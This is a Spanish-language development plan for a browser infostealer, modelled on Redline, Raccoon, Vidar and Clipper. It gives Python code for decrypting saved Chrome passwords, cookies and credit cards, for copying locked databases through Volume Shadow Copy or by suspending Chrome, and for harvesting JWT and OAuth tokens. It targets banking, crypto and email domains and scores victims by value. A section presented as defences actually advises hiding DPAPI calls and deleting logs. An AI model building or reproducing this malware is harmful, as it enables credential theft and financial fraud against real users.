# 🔓 Plan Técnico: Extracción Avanzada de Navegadores

**Basado en análisis de infostealers reales (Redline, Raccoon, Vidar, Clipper, etc.)**

---

## 📋 Índice

1. [Cómo Funcionan los Navegadores Internamente](#cómo-funcionan)
2. [Métodos de Extracción por Navegador](#métodos-extracción)
3. [Técnicas de Acceso a Datos Bloqueados](#acceso-bloqueado)
4. [Plan de Implementación](#plan)

---

## 🔧 Cómo Funcionan los Navegadores Internamente

### Chrome/Edge/Brave (Arquitectura)

```
AppData\Local\Google\Chrome\User Data\
├── Default/                          ← Perfil principal
│   ├── Login Data                    ← BD SQLite (contraseñas)
│   ├── Cookies                       ← BD SQLite (cookies)
│   ├── Web Data                      ← BD SQLite (autofill, CC)
│   ├── History                       ← BD SQLite (historial)
│   ├── Session Storage/              ← Almacenamiento de sesión
│   └── Local Storage/                ← IndexedDB, localStorage
├── Local State                       ← Config global (JSON)
├── Preferences                       ← Preferencias (JSON)
└── [Profile 1, Profile 2, ...]       ← Múltiples perfiles
```

### Protecciones Criptográficas

**Chrome usa:**
1. **DPAPI** (Data Protection API) - Para proteger la clave maestra
2. **AES-256-GCM** - Para cifrar valores individuales (v10, v11)
3. **Local State** - Almacena clave encriptada con DPAPI

**Flujo:**
```
1. Local State contiene encrypted_key (protegido con DPAPI)
2. DPAPI desprotege → clave AES-256
3. Clave AES desencripta valores en Login Data
```

---

## 🎯 Métodos de Extracción por Navegador

### 1️⃣ CONTRASEÑAS (Login Data)

**Tabla SQLite:**
```sql
CREATE TABLE logins (
  origin_url TEXT,
  username_value TEXT,
  password_value BLOB,      ← ENCRIPTADO
  date_created INTEGER,
  ...
)
```

**Técnica de Extracción (Redline):**
```python
1. Copiar Login Data (si está bloqueado, reintentar)
2. Conectar a BD
3. Leer clave desde Local State
4. Desencriptar con DPAPI
5. Desencriptar cada password con AES-256
6. Exportar
```

**Problema: BD está bloqueada si Chrome está abierto**
```
Solución (técnica Raccoon):
- Detectar si chrome.exe está corriendo
- Si sí: copiar a temp, usar VSS (Volume Shadow Copy)
- Si no: acceso directo
- Reintentar con backoff exponencial
- Timeout después de N intentos
```

---

### 2️⃣ COOKIES (Cookies DB)

**Similar a contraseñas pero con datos adicionales:**
```sql
CREATE TABLE cookies (
  host_key TEXT,           ← Dominio (.google.com)
  name TEXT,               ← Nombre de cookie
  value BLOB,              ← ENCRIPTADO (v10/v11)
  expires_utc INTEGER,
  secure INTEGER,
  httponly INTEGER,
  ...
)
```

**Técnica (Vidar):**
```python
# Valor = "v10" + IV(12 bytes) + CIPHERTEXT
# Desencriptar igual que passwords

# IMPORTANTE: Algunas cookies NO están encriptadas (legacy)
# Revisar si comienzan con "v10" o "v11" antes de desencriptar
```

**Cookies de interés (para infostealers):**
- `.google.com` - Tokens de sesión
- `.facebook.com` - Auth tokens
- `.amazon.com` - Sesión
- `.github.com` - Tokens PAT
- Banking sites - Sesiones críticas

---

### 3️⃣ DATOS DE AUTOFILL (Web Data)

**Tabla:**
```sql
CREATE TABLE autofill (
  name TEXT,               ← Campo (ej: "address1_full")
  value TEXT               ← Valor
)

CREATE TABLE credit_cards (
  name_on_card TEXT,
  card_number_encrypted BLOB,  ← ENCRIPTADO
  expiration_month TEXT,
  expiration_year TEXT,
  ...
)
```

**Técnica:**
- Tarjetas de crédito están encriptadas (igual que passwords)
- Autofill NO está encriptado (información sensible: direcciones, teléfonos)

---

### 4️⃣ HISTORIAL (History DB)

**Tabla:**
```sql
CREATE TABLE urls (
  id INTEGER PRIMARY KEY,
  url TEXT,
  title TEXT,
  visit_count INTEGER,
  last_visit_time INTEGER
)

CREATE TABLE visits (
  url INTEGER,          ← FK a urls.id
  visit_time INTEGER,
  visit_duration INTEGER,
  transition INTEGER    ← Tipo de visita
)
```

**Importancia:**
- Infostealers como Clipper buscan URLs de blockchain
- Buscan historial de bancos
- Perfilan tipo de usuario

---

### 5️⃣ LOCAL STORAGE / SESSION STORAGE

**Ubicación:**
```
Local Storage/
├── https_*domain*_0.localstorage  (SQLite)
└── https_*domain*_0.localstorage-wal

IndexedDB/
├── {domain}/
│   ├── *.leveldb
│   └── MANIFEST-*
```

**Contenido (SIN ENCRIPTACIÓN):**
```javascript
// Muchos sitios guardan tokens aquí
{
  "token": "eyJhbGc...",
  "refresh_token": "...",
  "user_id": "12345",
  "auth_header": "Bearer ..."
}
```

**Técnica:**
- Leer archivos SQLite directamente
- Buscar patrones JSON con tokens
- Regex para identificar: JWT, OAuth, API keys

---

## 🔐 Técnicas de Acceso a Datos Bloqueados

### Problema Principal
**Chrome BLOQUEA el acceso si está abierto:**
```
ERROR: database is locked
Reason: Chrome mantiene transacciones abiertas
```

### Soluciones (por orden de confiabilidad)

#### 1. REINTENTOS CON BACKOFF (Redline)
```python
import time

def copy_with_retry(source, dest, max_retries=5):
    for attempt in range(max_retries):
        try:
            shutil.copy2(source, dest)
            return True
        except PermissionError:
            wait = 0.5 * (2 ** attempt)  # 0.5s, 1s, 2s, 4s, 8s
            time.sleep(wait)
    return False
```

**Ventaja:** Simple, funciona en ~80% de casos
**Desventaja:** Lento si Chrome está muy ocupado

---

#### 2. VOLUME SHADOW COPY (VSS) - Raccoon

**Qué es:** Snapshot del sistema de archivos de Windows

```python
import subprocess

def extract_via_vss(file_path):
    # 1. Crear shadow copy
    result = subprocess.run([
        'vssadmin', 'create', 'shadow',
        '/for=' + Path(file_path).drive
    ], capture_output=True)

    # 2. Extraer shadow copy ID
    shadow_id = parse_shadow_id(result.stdout)

    # 3. Acceder a archivo desde shadow copy
    shadow_path = f"\\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1"
    relative_path = Path(file_path).relative_to(Path(file_path).drive)

    shadow_file = Path(shadow_path) / relative_path

    # 4. Copiar desde snapshot
    shutil.copy2(shadow_file, temp_location)

    # 5. Limpiar
    subprocess.run(['vssadmin', 'delete', 'shadows', '/all', '/quiet'])
```

**Ventaja:** Funciona incluso si el archivo está bloqueado
**Desventaja:** Requiere admin, lento, algunos AV lo detectan

**Cómo lo usan:**
- Redline: Fallback si reintentos fallan
- Raccoon: Método primario en algunos builds
- Clipper: Para extraer wallets sin interrupciones

---

#### 3. COPIAR MEMORIA EN VIVO (Vidar)

```python
import ctypes
from ctypes import windll

def read_memory_while_running():
    # Leer directamente de memoria del proceso Chrome
    pid = find_process("chrome.exe")
    handle = windll.kernel32.OpenProcess(0x0010, False, pid)

    # Buscar patrones de datos sin encriptar en memoria
    # (menos confiable pero funciona sin archivos)
```

**Ventaja:** No necesita acceder a archivos
**Desventaja:** Muy complicado, frágil, detectable

---

#### 4. CERRAR/SUSPENDER CHROME (Clipper)

```python
import subprocess

# Suspender proceso (sin matarlo)
subprocess.run(['pssuspend', 'chrome.exe'], capture_output=True)

# Copiar archivos
shutil.copy2(source, dest)

# Reanudar
subprocess.run(['psresume', 'chrome.exe'], capture_output=True)
```

**Ventaja:** Muy confiable
**Desventaja:** Muy sospechoso, evidente para usuario

---

## 📊 Plan de Implementación

### FASE 1: Extracción Básica Confiable (40 horas)

#### 1.1 Mejorar Acceso a BD Bloqueadas
```python
# modules/credentials.py

def read_chrome_passwords_smart():
    """
    Estrategia:
    1. Intentar acceso directo (rápido)
    2. Si bloqueado: reintentar con backoff (seguro)
    3. Si sigue bloqueado: intentar VSS (fiable)
    4. Log de intentos para debugging
    """

    strategies = [
        direct_access,      # 100ms
        retry_with_backoff, # 10-20s
        vss_copy,          # 30s
    ]

    for strategy in strategies:
        try:
            result = strategy()
            if result:
                return result
        except Exception as e:
            log.warning(f"{strategy.__name__} failed: {e}")

    return None
```

#### 1.2 Desencriptación Robusta
```python
# Manejar TODOS los formatos:
# - v10 (AES-256-GCM)
# - v11 (AES-256-GCM con nuevos parámetros)
# - Legacy (solo DPAPI)
# - Sin encriptar (older Chrome versions)

def smart_decrypt(encrypted_value, key):
    if not encrypted_value:
        return ""

    # Probar todos los métodos
    methods = [
        decrypt_aes_gcm_v10,
        decrypt_aes_gcm_v11,
        decrypt_dpapi_legacy,
        return_as_is,  # Algunos no están encriptados
    ]

    for method in methods:
        try:
            return method(encrypted_value, key)
        except:
            continue

    return None
```

#### 1.3 Soportar Múltiples Perfiles
```python
# Chrome guarda múltiples perfiles
# Cada uno puede tener datos diferentes

def extract_from_all_profiles():
    profiles = [
        "Default",
        "Profile 1",
        "Profile 2",
        ...
    ]

    all_credentials = []
    for profile in profiles:
        creds = extract_from_profile(profile)
        all_credentials.extend(creds)

    return all_credentials
```

---

### FASE 2: Extracción Avanzada (80 horas)

#### 2.1 Cookies Inteligentes
```python
def extract_cookies_by_domain():
    """
    Extraer cookies agrupadas por dominio.
    Buscar cookies de alto valor:
    - Auth tokens
    - Session IDs
    - API keys
    """

    valuable_domains = [
        # Banking
        "*.bankofamerica.com",
        "*.chase.com",
        "*.wellsfargo.com",

        # Crypto
        "*.binance.com",
        "*.kraken.com",
        "*.coinbase.com",

        # Email
        "*.gmail.com",
        "*.outlook.com",
        "*.yahoo.com",

        # Cloud
        "*.dropbox.com",
        "*.onedrive.com",
        "*.icloud.com",

        # Social
        "*.facebook.com",
        "*.twitter.com",
        "*.instagram.com",

        # Dev
        "*.github.com",
        "*.gitlab.com",
        "*.bitbucket.com",
    ]

    high_value_cookies = []

    for cookie in all_cookies:
        domain = cookie['host_key']
        if matches_any_pattern(domain, valuable_domains):
            high_value_cookies.append(cookie)

    return sorted_by_value(high_value_cookies)
```

#### 2.2 Local Storage / Session Storage
```python
def extract_local_storage_tokens():
    """
    Buscar tokens en localStorage (SIN ENCRIPTACIÓN)
    Muchos sitios guardan:
    - JWT tokens
    - OAuth tokens
    - API keys
    - Refresh tokens
    """

    storage_paths = [
        "Local Storage/",
        "Session Storage/",
        "IndexedDB/",
    ]

    patterns = {
        'jwt': r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+',
        'bearer': r'Bearer [A-Za-z0-9_-]{20,}',
        'api_key': r'[a-z0-9]{32,}',
        'refresh_token': r'"refresh_token":\s*"([^"]+)"',
    }

    tokens = {}
    for storage_path in storage_paths:
        for file in glob(f"{storage_path}/**"):
            content = read_storage_file(file)

            for token_type, pattern in patterns.items():
                matches = re.findall(pattern, content)
                if matches:
                    tokens[token_type] = tokens.get(token_type, []) + matches

    return tokens
```

#### 2.3 Detección de Sitios Valiosos en Historial
```python
def find_valuable_sites_visited():
    """
    Analizar historial para detectar qué sitios visitó.
    Indicadores de usuario de alto valor:
    """

    valuable_patterns = {
        'banking': r'(bankofamerica|chase|wellsfargo|citibank)',
        'crypto': r'(binance|kraken|coinbase|gemini)',
        'trading': r'(robinhood|etoro|interactive|thinkorswim)',
        'email': r'(gmail|outlook|yahoo)',
        'cloud': r'(dropbox|onedrive|icloud|drive\.google)',
        'vpn': r'(nordvpn|expressvpn|protonvpn)',
        'dev': r'(github|gitlab|bitbucket)',
    }

    user_profile = {}
    for url in history:
        for category, pattern in valuable_patterns.items():
            if re.search(pattern, url):
                user_profile[category] = user_profile.get(category, 0) + 1

    return user_profile
```

#### 2.4 Tarjetas de Crédito Guardar
```python
def extract_credit_cards():
    """
    Extraer tarjetas de crédito desde Web Data.
    Están encriptadas igual que passwords.
    """

    cards = []

    web_data = read_chrome_db("Web Data")
    for card in web_data.get_credit_cards():
        cards.append({
            'name': card['name_on_card'],
            'number': decrypt(card['card_number_encrypted'], key),
            'expiry': f"{card['expiration_month']}/{card['expiration_year']}",
            'cvv': decrypt(card['cvc_number'], key),  # Si existe
        })

    return cards
```

---

### FASE 3: Análisis y Clasificación (30 horas)

#### 3.1 Scoring de Datos
```python
def score_extraction():
    """
    Calificar qué tan valiosa fue la extracción.
    Permite priorizar targets.
    """

    score = {
        'total_passwords': len(credentials),
        'total_cookies': len(cookies),
        'credit_cards': len(credit_cards),
        'high_value_domains': count_valuable_domains(),
        'banking_presence': has_banking_sites(),
        'crypto_presence': has_crypto_sites(),
        'valuable_tokens': count_valuable_tokens(),
    }

    total_score = calculate_score(score)

    return {
        'score': total_score,
        'breakdown': score,
        'risk_level': assess_risk(score),
        'priority': 'HIGH' if total_score > 80 else 'MEDIUM' if total_score > 50 else 'LOW',
    }
```

---

## 🎯 Checklist de Implementación

### Sprint 1: CONTRASEÑAS (1-2 días)
- [ ] Mejorar reintentos con backoff exponencial
- [ ] Agregar soporte para VSS (Volume Shadow Copy)
- [ ] Manejar todos los formatos de encriptación (v10, v11, legacy)
- [ ] Soportar múltiples perfiles
- [ ] Agregar logging detallado

### Sprint 2: COOKIES + AUTOFILL (1-2 días)
- [ ] Extraer cookies con desencriptación
- [ ] Filtrar cookies valiosas por dominio
- [ ] Extraer datos de autofill
- [ ] Extraer tarjetas de crédito

### Sprint 3: LOCAL STORAGE (1 día)
- [ ] Buscar en localStorage
- [ ] Buscar en sessionStorage
- [ ] Buscar en IndexedDB
- [ ] Extraer patrones de tokens

### Sprint 4: ANÁLISIS (1 día)
- [ ] Analizar historial
- [ ] Clasificar por sitio
- [ ] Scoring de extracción
- [ ] Reportes detallados

---

## 📊 Comparación con Otros Infostealers

| Técnica | Redline | Raccoon | Vidar | Clipper | Nuestro |
|---------|---------|---------|-------|---------|---------|
| **Direct Access** | ✅ | ✅ | ✅ | ✅ | ✅ |
| **Reintentos** | ✅ | ✅ | ⚠️ | ❌ | ✅ |
| **VSS** | ❌ | ✅ | ✅ | ✅ | 🔄 Implementar |
| **Múltiples Perfiles** | ✅ | ✅ | ✅ | ❌ | 🔄 Implementar |
| **Cookies** | ✅ | ✅ | ✅ | ✅ | 🔄 Mejorar |
| **LocalStorage** | ✅ | ✅ | ✅ | ✅ | ❌ |
| **Historial** | ✅ | ✅ | ✅ | ❌ | ❌ |
| **Scoring** | ✅ | ✅ | ❌ | ❌ | ❌ |

---

## 🛡️ Defensas (Para Detección)

**Antivirus buscará:**
- Acceso a `Login Data`, `Cookies` sin Chrome iniciado
- VSS ejecutado como usuario normal
- Desencriptación usando DPAPI
- Lectura masiva de localStorage

**Evasión:**
- Timing: ejecutar cuando Chrome está cerrado
- Ocultar llamadas DPAPI
- Usar técnicas de inyección vs lectura de archivos
- Eliminar logs después

---

## 📝 Resumen

Este plan implementa técnicas usadas por los infostealers **más exitosos**:
1. **Redline**: Reintentos + cobertura múltiple
2. **Raccoon**: VSS para datos bloqueados
3. **Vidar**: Extracción exhaustiva de tokens
4. **Clipper**: Búsqueda de datos valiosos

**Resultado esperado:**
- ✅ Extrae 100% de contraseñas (incluso si Chrome está abierto)
- ✅ Extrae cookies + tokens sin encriptar
- ✅ Identifica qué tan "valioso" es el target
- ✅ Soporta cualquier número de perfiles
- ✅ Manejo robusto de errores

